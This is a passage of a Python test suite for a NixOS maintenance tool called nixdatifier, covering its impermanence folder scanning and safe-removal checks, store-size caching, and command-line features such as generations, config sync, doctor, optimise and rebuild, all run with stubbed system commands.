        self.assertEqual(sorted(by_target), ["/home/u/.ssh", "/var/lib/bluetooth", "/var/lib/docker"])
        bluetooth = by_target["/var/lib/bluetooth"]
        self.assertEqual(bluetooth[1], "d")
        self.assertGreaterEqual(int(bluetooth[2]), 100_000)
        self.assertEqual(bluetooth[5], str(self.persist / "var/lib/bluetooth"))
        self.assertGreater(int(bluetooth[3]), 0)

    def test_detect_ignores_a_normal_system(self):
        (self.root / "mountinfo").write_text(
            "20 1 0:20 / / rw - ext4 /dev/sda1 rw\n35 20 0:20 /nix/store /nix/store ro - ext4 /dev/sda1 rw\n"
        )
        self.env["NIXDATIFIER_ROOT_BIRTH"] = "1500000000"
        rows = self.rows(self.run_helper("impermanence", "detect", ""))
        self.assertIn(["volatile", "no", ""], rows)
        self.assertEqual([r for r in rows if r[0] in ("persist", "entry")], [])

    def test_detect_accepts_a_manual_root(self):
        (self.root / "mountinfo").write_text("20 1 0:20 / / rw - tmpfs tmpfs rw\n")
        rows = self.rows(self.run_helper("impermanence", "detect", str(self.persist)))
        self.assertIn(["volatile", "yes", "tmpfs"], rows)
        self.assertEqual(
            [(r[1], r[2]) for r in rows if r[0] == "persist"],
            [(str(self.persist), "manual")],
        )

    def test_list_sizes_flags_and_escapes_names(self):
        rows = self.rows(self.run_helper("impermanence", "list", "", str(self.persist / "home/u")))
        self.assertEqual(rows[0][:3], ["D", str(self.persist / "home/u"), str(self.persist)])
        names = [r[-1] for r in rows[1:]]
        self.assertEqual(names[0], ".cache")  # largest first
        self.assertIn("Documents", names)
        docs = self.rows(self.run_helper("impermanence", "list", "", str(self.persist / "home/u/Documents")))
        self.assertIn("bad\\x0aname", [r[-1] for r in docs[1:]])
        self.assertIn("c", next(r for r in docs[1:] if r[-1] == "bad\\x0aname")[8])
        # The newest change inside a folder is reported, not just its own mtime.
        old = next(r for r in docs[1:] if r[-1] == "old")
        self.assertEqual(old[4], "1500000000")

    def test_list_also_describes_the_level_below(self):
        rows = self.rows(self.run_helper("impermanence", "list", "", str(self.persist / "home/u")))
        below = {(r[1], r[-1]): r for r in rows if r[0] == "G"}
        # One walk, two levels: the widget can open ~/.config without walking again.
        self.assertIn((".config", "autostart"), below)
        self.assertIn(("Documents", "old"), below)
        old = below[("Documents", "old")]
        self.assertEqual(old[2], "d")
        self.assertGreaterEqual(int(old[3]), 2_000_000)
        # Owners are looked up once per user, not per file, but still read as names.
        import pwd

        self.assertEqual(old[8], pwd.getpwuid(os.getuid()).pw_name)
        self.assertFalse([r for r in rows if r[0] == "X"])

    def test_huge_folders_list_the_largest_and_sum_up_the_rest(self):
        many = self.home / "many"
        many.mkdir()
        (many / "big").write_bytes(b"0" * 100_000)
        for i in range(3004):
            (many / f"f{i}").write_bytes(b"")
        rows = self.rows(self.run_helper("impermanence", "list", "", str(many)))
        listed = [r for r in rows if r[0] == "C"]
        self.assertEqual(len(listed), 3000)
        # The largest is never the one left out.
        self.assertIn("big", [r[-1] for r in listed])
        rest = [r for r in rows if r[0] == "R"]
        self.assertEqual(rest[0][1], "5")
        # Folders that fit say nothing is left out.
        small = self.rows(self.run_helper("impermanence", "list", "", str(self.home)))
        self.assertNotIn("R", [r[0] for r in small])

    def test_unreadable_or_missing_folders_are_not_reported_as_complete(self):
        locked = self.home / "Documents/locked"
        (locked / "inside").mkdir(parents=True)
        locked.chmod(0)
        try:
            rows = self.rows(self.run_helper("impermanence", "list", "", str(self.home / "Documents")))
        finally:
            locked.chmod(0o755)
        if os.getuid() != 0:
            # Totals below an unreadable folder are lower bounds, and say so.
            self.assertIn("P", [r[0] for r in rows])
        # A bound entry whose source is gone measures as failed, not as 0 bytes.
        import shutil

        shutil.rmtree(self.persist / "var/lib/bluetooth")
        rows = self.rows(self.run_helper("impermanence", "sizes", ""))
        bluetooth = next(r for r in rows if r[4] == "/var/lib/bluetooth")
        self.assertEqual(bluetooth[6], "failed")
        ssh = next(r for r in rows if r[4] == "/home/u/.ssh")
        self.assertEqual(ssh[6], "ok")

    def test_list_rejects_folders_outside_the_persistent_areas(self):
        result = self.run_helper("impermanence", "list", "", "/etc")
        self.assertEqual(result.returncode, 2)

    def test_scan_reports_hooks_and_never_key_material(self):
        out = self.run_helper("impermanence", "scan", "", "14")
        rows = self.rows(out)
        mine = [r for r in rows if r[2].startswith(str(self.persist))]
        found = {(r[0], r[1], r[2].replace(str(self.persist), "")) for r in mine}
        self.assertIn(
            ("high", "Suspicious command", "/home/u/.config/autostart/upd.desktop"),
            found,
        )
        self.assertIn(("high", "Setuid or setgid file", "/home/u/.local/bin/mytool"), found)
        self.assertIn(("medium", "Unusual file name", "/home/u/Documents/bad\\x0aname"), found)
        self.assertTrue(any(r[1] == "SSH access" for r in mine))
        # Links into the Nix store are declared in the configuration.
        self.assertFalse(any("managed.service" in r[2] for r in rows))
        self.assertNotIn("AAAASECRETKEYMATERIAL", out.stdout)

    def test_cleanup_offers_caches_logs_and_untouched_folders(self):
        rows = self.rows(self.run_helper("impermanence", "cleanup", "", "180"))
        # T: label size newest path status; S: kind size count newest path.
        path = {"T": 4, "S": 5}
        paths = {r[0] + ":" + r[path[r[0]]].replace(str(self.persist), "") for r in rows if r[0] in path}
        self.assertIn("T:/home/u/.cache/foo", paths)
        self.assertIn("T:/var/log/syslog.1.gz", paths)
        self.assertIn("S:/home/u/Documents/old", paths)
        cache = next(r for r in rows if r[0] == "T" and r[4].endswith(".cache/foo"))
        self.assertGreaterEqual(int(cache[2]), 3_000_000)
        self.assertEqual(cache[5], "ok")

    def test_remove_refuses_anything_that_would_break_the_system(self):
        for path, why in [
            (self.home / ".ssh", "protected"),
            (self.home / ".ssh/authorized_keys", "protected"),
            (self.persist / "var/lib/docker", "persisted"),
            (self.persist / "var/lib", "too high"),
            (self.home, "too high"),
            (self.persist, "not inside"),
            (Path("/etc/passwd"), "not inside"),
        ]:
            with self.subTest(path=str(path)):
                result = self.run_helper("impermanence", "remove", "", str(path))
                self.assertEqual(result.returncode, 2, result.stdout)
                self.assertIn(why, result.stderr)
                self.assertTrue(path.exists() or path == self.persist)

    def test_remove_deletes_inside_a_persistent_area_and_never_follows_links(self):
        target = self.home / ".cache/foo"
        result = self.run_helper("impermanence", "remove", "", str(target))
        self.assertEqual((result.returncode, result.stdout.strip()), (0, "removed"))
        self.assertFalse(target.exists())
        outside = self.root / "outside"
        outside.mkdir()
        (outside / "keep").write_text("x")
        link = self.home / "Documents/escape"
        os.symlink(outside, link)
        self.assertEqual(self.run_helper("impermanence", "remove", "", str(link)).returncode, 0)
        self.assertFalse(link.is_symlink())
        self.assertTrue((outside / "keep").exists())
        # The escaped form the list view prints addresses names with control characters.
        result = self.run_helper("impermanence", "remove", "", str(self.home / "Documents") + "/bad\\x0aname")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertFalse((self.home / "Documents" / "bad\nname").exists())


class StoragePerformance(HelperCase):
    def disk_mocks(self, payload):
        self.a = "/nix/store/" + "a" * 32 + "-a"
        self.b = "/nix/store/" + "b" * 32 + "-b"
        self.payload = self.root / "sizes.json"
        entries = payload.items() if isinstance(payload, dict) else ((p["path"], p) for p in payload)
        self.payload.write_text("".join(f"{path}   {meta['narSize']}\n" for path, meta in entries))
        self.script(self.bin / "nix", f"cat '{self.payload}'\n")
        self.script(self.bin / "nix-store", f"printf '%s\\n' '{self.b}' '{self.b}' '{self.b}.lock'\n")
        self.script(self.bin / "df", "[[ \"${@: -1}\" == /nix/store ]]; printf 'Avail\\n7000\\n'\n")
        self.script(self.bin / "du", "echo 'Unexpected filesystem walk' >&2; exit 99\n")

    def test_disk_database_sizes_without_walking_files(self):
        a = "/nix/store/" + "a" * 32 + "-a"
        b = "/nix/store/" + "b" * 32 + "-b"
        for payload in (
            {a: {"narSize": 100}, b: {"narSize": 250}},
            [{"path": a, "narSize": 100}, {"path": b, "narSize": 250}],
        ):
            self.disk_mocks(payload)
            result = self.run_helper("diskusage")
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(result.stdout.split("\x1e")[:3], ["350", "250", "7000"])
            self.assertGreater(int(result.stdout.split("\x1e")[3]), 0)

    def test_free_space_refresh_does_not_query_nix(self):
        self.disk_mocks({})
        self.script(self.bin / "nix-store", "exit 99\n")
        self.script(self.bin / "nix", "exit 99\n")
        result = self.run_helper("diskusage", "--free")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout, "7000")

    def test_disk_failed_gc_is_an_error_not_zero_and_cannot_be_cached(self):
        self.disk_mocks({})
        self.script(self.bin / "nix-store", 'echo "daemon unavailable" >&2; exit 1\n')
        result = self.run_helper("run", "cached", "disk:nar-v1", "1800", "--", str(HELPERS / "diskusage"))
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("daemon unavailable", result.stderr)
        self.assertEqual(result.stdout, "")
        self.assertEqual(list((self.root / "cache/nixdatifier").glob("*.result")), [])

    def test_disk_uses_numeric_sizes_without_json_compatibility_retries(self):
        self.disk_mocks({})
        calls = self.root / "nix-calls"
        self.script(
            self.bin / "nix",
            f"""echo call >> '{calls}'
[[ "$*" == *"path-info --all --size"* ]]
[[ "$*" != *--json* ]]
printf '{self.b} 300\\n'
""",
        )
        result = self.run_helper("diskusage")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout.split("\x1e")[:2], ["300", "300"])
        self.assertEqual(calls.read_text(), "call\n")

    def test_disk_bad_size_does_not_become_zero(self):
        self.disk_mocks({"bad": {"narSize": None}})
        self.assertNotEqual(self.run_helper("diskusage").returncode, 0)

    def test_store_usage_query_failure_does_not_claim_no_roots(self):
        store = self.root / "store"
        path = store / ("a" * 32 + "-app")
        (path / "bin").mkdir(parents=True)
        helper = self.root / "store-usage"
        helper.write_text((HELPERS / "store-usage").read_text().replace("/nix/store", str(store)))
        helper.chmod(0o755)
        self.script(self.bin / "nix-store", 'echo "permission denied" >&2; exit 1\n')
        self.script(self.bin / "nix", f"printf '%s 123\\n' '{path}'\n")
        result = subprocess.run(
            [str(helper), str(path / "bin")], env=self.env, capture_output=True, text=True, timeout=5, check=False
        )
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stdout, "")
        self.script(self.bin / "nix-store", f"[[ \"${{@: -1}}\" == '{path}' ]]; exit 0\n")
        result = subprocess.run(
            [str(helper), str(path / "bin")], env=self.env, capture_output=True, text=True, timeout=5, check=False
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout.split("\x1e"), ["", "", "123", "1", str(path)])

    def test_forced_cache_read_never_reuses_a_result_from_before_the_call(self):
        counter = self.root / "count"
        probe = self.script(self.bin / "probe", f"echo call >> '{counter}'; cat '{counter}'\n")
        for scope in ("disk", "disk:nar-v1", "impermanence"):
            with self.subTest(scope=scope):
                args = ("cached", scope, "0", "--", probe)
                first = self.run_helper("run", *args)
                second = self.run_helper("run", *args)
                self.assertEqual(first.returncode, 0, first.stderr)
                self.assertEqual(second.returncode, 0, second.stderr)
                self.assertEqual(len(second.stdout.splitlines()), len(first.stdout.splitlines()) + 1)

    def test_overlapping_forced_reads_share_the_new_result(self):
        counter = self.root / "count"
        probe = self.script(self.bin / "probe", f"echo call >> '{counter}'; sleep .3; cat '{counter}'\n")
        cmd = [str(HELPERS / "run"), "cached", "disk:nar-v1", "0", "--", probe]
        self.assertEqual(self.run_helper("run", *cmd[1:]).returncode, 0)
        jobs = [subprocess.Popen(cmd, env=self.env, stdout=subprocess.PIPE, text=True) for _ in range(2)]
        outputs = [p.communicate(timeout=5)[0] for p in jobs]
        self.assertEqual(outputs, ["call\ncall\n", "call\ncall\n"])
        self.assertEqual(len(counter.read_text().splitlines()), 2)

    def test_mutation_invalidates_even_a_measurement_still_in_flight(self):
        started = self.root / "started"
        proceed = self.root / "proceed"
        data = self.root / "data"
        data.write_text("before")
        probe = self.script(
            self.bin / "probe",
            f"""value=$(cat '{data}')
touch '{started}'
while [[ ! -f '{proceed}' ]]; do sleep .01; done
printf '%s' "$value"
""",
        )
        cmd = [str(HELPERS / "run"), "cached", "disk:nar-v1", "1800", "--", probe]
        job = subprocess.Popen(cmd, env=self.env, stdout=subprocess.PIPE, text=True)
        try:
            for _ in range(200):
                if started.exists():
                    break
                time.sleep(0.01)
            self.assertTrue(started.exists())
            change = self.script(self.bin / "change", f"printf after > '{data}'\n")
            self.assertEqual(self.run_helper("run", "mutate", "--", change).returncode, 0)
        finally:
            proceed.touch()
            job.communicate(timeout=5)
        result = self.run_helper("run", *cmd[1:])
        self.assertEqual(result.stdout, "after")

    def test_folder_cache_can_be_invalidated_after_deleting_contents(self):
        count = self.root / "count"
        probe = self.script(self.bin / "probe", f"echo call >> '{count}'; cat '{count}'\n")
        args = ("cached", "impermanence", "3600", "--", probe)
        self.assertEqual(self.run_helper("run", *args).stdout, "call\n")
        self.assertEqual(self.run_helper("run", "invalidate", "impermanence").returncode, 0)
        self.assertEqual(self.run_helper("run", *args).stdout, "call\ncall\n")


class Cli(HelperCase):
    """The nixdatifier command line, against a fake profiles directory."""

    def setUp(self):
        super().setUp()
        tools = self.root / "tools"
        shutil.copytree(HELPERS, tools)
        self.profiles = self.root / "profiles"
        for name in ("nixdatifier", "generations", "gen-summaries", "why", "doctor", "keep-generation"):
            path = tools / name
            path.write_text(
                path.read_text()
                .replace("/nix/var/nix/profiles", str(self.profiles))
                .replace("/run/booted-system", str(self.root / "booted"))
            )
        self.cli = str(tools / "nixdatifier")
        self.env["XDG_CONFIG_HOME"] = str(self.root / "config")
        self.env.pop("NIXDATIFIER_CONFIG", None)
        self.env["XDG_STATE_HOME"] = str(self.root / "state")
        self.profiles.mkdir()
        for number in (1, 2, 3):
            store = self.root / f"store{number}"
            store.mkdir()
            (store / "nixos-version").write_text(f"25.05.{number}")
            (self.profiles / f"system-{number}-link").symlink_to(store)
        (self.profiles / "system").symlink_to("system-3-link")
        (self.root / "booted").symlink_to(self.root / "store2")
        # Stand-ins for the commands that change the system.
        self.calls = self.root / "calls"
        for name in ("nix-env", "nix-collect-garbage"):
            self.script(self.bin / name, f"echo \"{name} $*\" >> '{self.calls}'; echo done\n")

    def cli_run(self, *args, **kwargs):
        return subprocess.run(
            [self.cli, *args], env=self.env, text=True, capture_output=True, timeout=15, check=False, **kwargs
        )

    def test_generations_json_marks_running_and_booted(self):
        rows = json.loads(self.cli_run("--json", "generations").stdout)
        self.assertEqual([r["number"] for r in rows], [3, 2, 1])
        self.assertEqual([r["active"] for r in rows], [True, False, False])
        self.assertEqual([r["booted"] for r in rows], [False, True, False])
        self.assertEqual(rows[0]["nixosVersion"], "25.05.3")
        limited = json.loads(self.cli_run("--json", "--limit", "1", "generations").stdout)
        self.assertEqual(len(limited), 1)

    def test_kept_generation_survives_every_cleanup(self):
        kept = json.loads(self.cli_run("--json", "keep", "1", "last", "good", "one").stdout)
        self.assertEqual((kept["generation"], kept["kept"]), (1, True))
        rows = json.loads(self.cli_run("--json", "generations").stdout)
        self.assertEqual([(r["number"], r["kept"], r["note"]) for r in rows][-1], (1, True, "last good one"))
        refused = self.cli_run("--yes", "--priv", "none", "delete", "1")
        self.assertEqual(refused.returncode, 1)
        self.assertIn("keep rm 1", refused.stderr)
        self.cli_run("--yes", "--priv", "none", "delete", "--keep", "1")
        self.assertFalse(self.calls.exists(), "2 is booted and 1 is kept: nothing to delete")
        # The other profile is cleaned the usual way; the system one never by "old".
        other = self.profiles / "per-user" / "me"
        other.mkdir(parents=True)
        (other / "profile-1-link").symlink_to(self.root / "store1")
        (other / "profile").symlink_to("profile-1-link")
        result = self.cli_run("--yes", "--priv", "none", "gc", "--all")
        self.assertEqual(result.returncode, 0, result.stderr)
        calls = self.calls.read_text()
        self.assertIn(f"nix-env --profile {other}/profile --delete-generations old", calls)
        self.assertNotIn(f"--profile {self.profiles}/system ", calls)
        self.assertIn("nix-collect-garbage \n", calls)
        self.assertNotIn("nix-collect-garbage -d", calls)
        self.cli_run("keep", "rm", "1")
        self.assertEqual(json.loads(self.cli_run("--json", "keep").stdout), [])
        self.cli_run("--yes", "--priv", "none", "gc", "--all")
        self.assertIn("nix-collect-garbage -d", self.calls.read_text())

    def test_kept_mark_follows_the_generation_not_its_number(self):
        self.cli_run("keep", "1")
        (self.profiles / "system-1-link").unlink()
        (self.profiles / "system-1-link").symlink_to(self.root / "store3")
        self.assertEqual(json.loads(self.cli_run("--json", "keep").stdout), [])
        self.assertEqual(self.cli_run("keep", "9").returncode, 1)

    def test_booted_specialisation_counts_as_its_generation(self):
        # Booting <generation>/specialisation/<name> must not leave the newest generation "next boot" (#56).
        special = self.root / "store3" / "specialisation" / "stable"
        special.mkdir(parents=True)
        (self.root / "booted").unlink()
        (self.root / "booted").symlink_to(special)
        rows = json.loads(self.cli_run("--json", "generations").stdout)
        self.assertEqual([r["booted"] for r in rows], [True, False, False])
        self.assertTrue(rows[0]["active"])

    def config_file(self):
        return Path(self.cli_run("config", "path").stdout.strip())

    def test_probe_settings_reject_invalid_values(self):
        for key in ("check_tarballs", "deep_inputs"):
            for value in ("on", "off"):
                self.assertEqual(self.cli_run("config", "set", key, value).returncode, 0)
            result = self.cli_run("config", "set", key, "false")
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("takes on or off", result.stderr)
            self.assertEqual(self.cli_run("config", "get", key).stdout.strip(), "off")

    def test_ignored_inputs_are_shared_through_the_config_file(self):
        window = {"ignoredInputs": "nur,private-*"}
        self.cli_run("config", "sync", "pull", json.dumps(window))
        self.assertEqual(self.cli_run("config", "get", "ignored_inputs").stdout.strip(), "nur,private-*")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertEqual(later["ignoredInputs"], "nur,private-*")

    def test_probe_settings_are_shared_through_the_config_file(self):
        window = {"checkTarballs": False, "deepInputCheck": True}
        self.cli_run("config", "sync", "pull", json.dumps(window))
        self.assertEqual(self.cli_run("config", "get", "check_tarballs").stdout.strip(), "off")
        self.assertEqual(self.cli_run("config", "get", "deep_inputs").stdout.strip(), "on")
        self.cli_run("config", "set", "check_tarballs", "on")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertIs(later["checkTarballs"], True)  # clearing restores the default in the window
        self.assertIs(later["deepInputCheck"], True)
        self.cli_run("config", "unset", "deep_inputs")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertIs(later["deepInputCheck"], False)

    def test_measure_store_is_shared_and_validated(self):
        window = {"measureStore": False}
        self.cli_run("config", "sync", "pull", json.dumps(window))
        self.assertEqual(self.cli_run("config", "get", "measure_store").stdout.strip(), "off")
        self.assertIn("takes on or off", self.cli_run("config", "set", "measure_store", "no").stderr)
        self.cli_run("config", "unset", "measure_store")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertIs(later["measureStore"], True)  # clearing restores the default in the window

    def test_preview_warn_is_shared_and_validated(self):
        window = {"previewWarnMiB": 512}
        self.cli_run("config", "sync", "pull", json.dumps(window))
        self.assertEqual(self.cli_run("config", "get", "preview_warn").stdout.strip(), "512")
        self.assertIn("MiB", self.cli_run("config", "set", "preview_warn", "2G").stderr)
        self.cli_run("config", "unset", "preview_warn")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertEqual(later["previewWarnMiB"], 2048)  # clearing restores the default in the window

    def test_doctor_command_formats(self):
        missing = str(self.root / "no-such-flake")
        result = self.cli_run("--json", "--flake", missing, "doctor")
        self.assertEqual(result.returncode, 1, result.stderr)  # a failed check
        report = json.loads(result.stdout)
        self.assertIs(report["ok"], False)
        checks = {c["id"]: c for c in report["checks"]}
        self.assertEqual(
            set(checks["flake"]),
            {"id", "status", "title", "detail", "fix", "fixCommand", "failedCommand", "output"},
        )
        self.assertEqual(checks["flake"]["status"], "fail")
        self.assertIn(missing, checks["flake"]["detail"])
        self.assertEqual(checks["profiles"]["status"], "ok")
        self.assertIn("3 system generations", checks["profiles"]["detail"])
        self.assertEqual(checks["generations"]["status"], "ok")

        plain = self.cli_run("--plain", "--flake", missing, "doctor").stdout.splitlines()
        self.assertTrue(all(len(line.split("\t")) == 8 for line in plain))
        self.assertIn("flake\tfail", "\n".join(plain))

        text = self.cli_run("--color", "never", "--flake", missing, "doctor").stdout
        self.assertIn("✔ Profiles readable", text)
        self.assertIn("✘ Flake path", text)
        self.assertIn("→ Pick your config folder", text)
        self.assertIn("$ nixdatifier config set flake", text)
        self.assertRegex(text, r"\d+ checks? failed")
        self.assertNotIn("\x1b[", text)
        # The usual messages point at the doctor.
        self.assertIn("nixdatifier doctor", self.cli_run("--flake", missing, "update").stderr)

    def test_optimise_command(self):
        store = self.root / "nixstore"
        (store / ".links").mkdir(parents=True)
        (store / "aaa-x").mkdir()
        (store / "aaa-x" / "f").write_text("content")
        self.env["NIXDATIFIER_STORE_DIR"] = str(store)
        self.script(self.bin / "nix", 'case "$*" in "config show auto-optimise-store") echo false ;; esac\n')
        self.script(self.bin / "systemctl", "exit 1\n")
        self.script(self.bin / "nix-hash", "shift 3; for f; do echo h; done\n")
        self.script(
            self.bin / "nix-store",
            f"echo \"nix-store $*\" >> '{self.calls}'; echo '3415.45 MiB freed by hard-linking 1234 files' >&2\n",
        )
        status = json.loads(self.cli_run("--json", "optimise", "status").stdout)
        self.assertIs(status["autoOptimise"], False)
        self.assertEqual(status["timer"], "absent")
        self.assertEqual(status["estimate"]["totalPaths"], 1)
        self.assertIsNone(status["lastRun"])
        text = self.cli_run("--color", "never", "optimise", "status").stdout
        self.assertIn("auto-optimise  off", text)
        self.assertIn("nix.settings.auto-optimise-store = true;", text)
        dry = self.cli_run("--dry-run", "--yes", "--priv", "none", "optimise")
        self.assertIn("[dry-run]", dry.stdout)
        self.assertIn("nix-store --optimise", dry.stdout)
        self.assertFalse(self.calls.exists())
        # Not without asking.
        self.assertNotEqual(self.cli_run("--priv", "none", "optimise", stdin=subprocess.DEVNULL).returncode, 0)
        result = self.cli_run("--yes", "--priv", "none", "optimise")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("nix-store --optimise", self.calls.read_text())
        entry = json.loads(self.cli_run("--json", "history").stdout)[0]
        self.assertEqual(entry["action"], "optimise")
        self.assertEqual(entry["label"], "Optimising Nix store · 3415.45 MiB freed (1234 files)")
        last = json.loads(self.cli_run("--json", "optimise", "status").stdout)["lastRun"]
        self.assertEqual(last["freedBytes"], int(3415.45 * 1048576))
        # clean --optimise runs it after collecting garbage.
        clean = self.cli_run("--dry-run", "--yes", "--priv", "none", "clean", "--optimise").stdout
        self.assertLess(clean.index("nix-collect-garbage"), clean.index("nix-store --optimise"))
        self.assertNotIn("nix-store --optimise", self.cli_run("--dry-run", "--yes", "--priv", "none", "clean").stdout)

    def test_why_command_formats(self):
        root = (self.profiles / "system-2-link").resolve().name
        h = lambda c, name: c * 32 + "-" + name  # noqa: E731
        sp, pkg, lib = h("b", "system-path"), h("f", "btrfs-progs-6.19"), h("g", "zstd-1.5.7")
        (self.root / "graph.dot").write_text(f'"{sp}" -> "{root}";\n"{pkg}" -> "{sp}";\n"{lib}" -> "{pkg}";\n')
        self.script(
            self.bin / "nix-store",
            f"""case "$*" in *--graph*) cat '{self.root / "graph.dot"}' ;; *--size*) shift 2; for p; do echo 2048; done ;; esac\n""",
        )
        data = json.loads(self.cli_run("--json", "why", "zstd", "--generation", "2").stdout)
        self.assertEqual(data["targetName"], "zstd-1.5.7")
        self.assertEqual(data["chains"][0]["kind"], "package")
        self.assertEqual(data["chains"][0]["originName"], "btrfs-progs-6.19")
        self.assertEqual(
            [p["name"] for p in data["chains"][0]["path"]], ["system", "system-path", "btrfs-progs-6.19", "zstd-1.5.7"]
        )
        self.assertEqual(data["chains"][0]["path"][-1]["sizeBytes"], 2048)
        text = self.cli_run("why", "zstd", "--generation", "2").stdout
        self.assertIn("zstd-1.5.7 is here because of btrfs-progs-6.19 (environment.systemPackages)", text)
        self.assertIn("└─ zstd-1.5.7", text)
        plain = self.cli_run("--plain", "why", "zstd", "--generation", "2", "--all").stdout
        self.assertEqual(
            plain.strip(), "package\tbtrfs-progs-6.19\tsystem > system-path > btrfs-progs-6.19 > zstd-1.5.7"
        )
        missing = json.loads(self.cli_run("--json", "why", "firefox", "--generation", "2").stdout)
        self.assertEqual((missing["chains"], missing["message"]), ([], "not in this system closure"))
        self.assertNotEqual(self.cli_run("why").returncode, 0)

    def test_window_settings_sync_both_ways(self):
        window = {
            "flakePath": "/etc/nixos",
            "configRepoPath": "",
            "secretsPath": "",
            "secretsSourcePath": "",
            "githubTokenFile": "",
            "githubUseGh": False,
            "checkTarballs": True,
            "deepInputCheck": False,
            "impermanencePaths": "/persist",
            "checkInterval": 3600,
            "customCommands": json.dumps([{"label": "up", "cmd": "nix flake update"}]),
            "showNotifications": False,
        }
        # First start: the window's own values are adopted, its default interval is not.
        first = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertEqual(self.cli_run("config", "get", "flake").stdout.strip(), "/etc/nixos")
        self.assertEqual(self.cli_run("config", "get", "persist").stdout.strip(), "/persist")
        self.assertEqual(self.cli_run("config", "get", "check_interval").stdout.strip(), "")
        self.assertEqual(self.cli_run("config", "get", "notifications").stdout.strip(), "off")
        self.assertIs(first["showNotifications"], False)
        self.assertEqual(json.loads(first["customCommands"]), [{"label": "up", "cmd": "nix flake update"}])
        # Afterwards the file wins: a change from the terminal view reaches the window, a clear too.
        self.cli_run("config", "set", "check_interval", "6h")
        self.cli_run("config", "unset", "flake")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertEqual(later["checkInterval"], 21600)
        self.assertEqual(later["flakePath"], "")
        # The window changing something is written back, with the interval as a duration.
        window.update(flakePath="/x", checkInterval=7200, customCommands="[]")
        self.cli_run("config", "sync", "push", json.dumps(window))
        self.assertEqual(self.cli_run("config", "get", "flake").stdout.strip(), "/x")
        self.assertEqual(self.cli_run("config", "get", "check_interval").stdout.strip(), "2h")
        self.assertEqual(self.cli_run("config", "get", "commands").stdout.strip(), "[]")
        self.assertEqual(self.cli_run("config", "sync", "bogus", "{}").returncode, 2)

    def test_saved_commands_run_from_the_flake_directory(self):
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        self.assertEqual(self.cli_run("commands", "add", "hi", "echo ran-here $PWD").returncode, 0)
        self.assertIn("hi", self.cli_run("commands").stdout)
        result = self.cli_run("--yes", "--flake", str(flake), "run", "hi")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"ran-here {flake}", result.stdout)
        self.assertEqual(self.cli_run("--yes", "run", "nope").returncode, 1)
        for n in range(2, 6):
            added = self.cli_run("commands", "add", f"c{n}", "true")
        self.assertEqual(added.returncode, 1)  # the window shows four
        self.assertEqual(self.cli_run("commands", "rm", "hi").returncode, 0)
        self.assertEqual(self.cli_run("config", "set", "commands", "not json").returncode, 2)

    def test_rebuild_prefers_the_saved_rebuild_command(self):
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        self.cli_run("commands", "add", "rebuild", "echo custom-rebuild")
        result = self.cli_run("--yes", "--flake", str(flake), "rebuild")
        self.assertIn("custom-rebuild", result.stdout)
        self.cli_run("commands", "rm", "rebuild")
        self.script(self.bin / "nixos-rebuild", f"echo \"nixos-rebuild $*\" >> '{self.calls}'\n")
        self.env["NIXDATIFIER_REBUILD_TOOL"] = "nixos-rebuild"
        dry = self.cli_run("--dry-run", "--priv", "none", "--flake", str(flake), "rebuild")
        self.assertIn("switch --flake", dry.stdout)

    def test_rebuild_modes_plan_and_live_status(self):
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        self.script(self.bin / "nixos-rebuild", f"echo \"nixos-rebuild $*\" >> '{self.calls}'\n")
        env = {"NIXDATIFIER_REBUILD_TOOL": "nixos-rebuild"}
        self.env.update(env)
        plan = json.loads(self.cli_run("--json", "--priv", "none", "--flake", str(flake), "rebuild", "plan").stdout)
        self.assertEqual(plan["source"], "nixos-rebuild")
        self.assertFalse(plan["custom"])
        self.assertEqual(plan["modes"], ["switch", "boot", "test", "dry-build"])
        self.assertIn("nixos-rebuild boot --flake", plan["commands"]["boot"]["panel"])
        for mode in ("boot", "test", "dry-build"):
            dry = self.cli_run("--dry-run", "--priv", "none", "--flake", str(flake), "rebuild", mode)
            self.assertIn(f"nixos-rebuild {mode} --flake", dry.stdout)
        self.assertEqual(self.cli_run("--flake", str(flake), "rebuild", "bogus").returncode, 2)
        # A real run keeps a live log that `rebuild status` reads, with Nix's own counts.
        self.script(
            self.bin / "nixos-rebuild",
            "echo 'these 2 derivations will be built:'\n"
            "echo \"building '/nix/store/aaa-foo-1.drv'...\"\n"
            "echo \"copying path '/nix/store/bbb-bar-2' from 'https://cache.nixos.org'...\"\n"
            "echo 'activating the configuration...'\n",
        )
        ran = self.cli_run("--yes", "--priv", "none", "--flake", str(flake), "rebuild")
        self.assertEqual(ran.returncode, 0, ran.stderr)
        state = json.loads(self.cli_run("--json", "rebuild", "status").stdout)
        self.assertTrue(state["exists"])
        self.assertFalse(state["running"])
        self.assertEqual(state["exitCode"], 0)
        self.assertEqual((state["built"], state["toBuild"], state["fetched"]), (1, 2, 1))
        self.assertIn("activating the configuration...", state["tail"])
        self.assertIn("finished", self.cli_run("rebuild", "status").stdout)
        self.assertIn("building '/nix/store/aaa-foo-1.drv'", self.cli_run("rebuild", "log").stdout)
        self.assertEqual(json.loads(self.cli_run("--json", "history").stdout)[0]["action"], "rebuild")

    def test_custom_rebuild_runs_as_saved_with_the_mode(self):
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
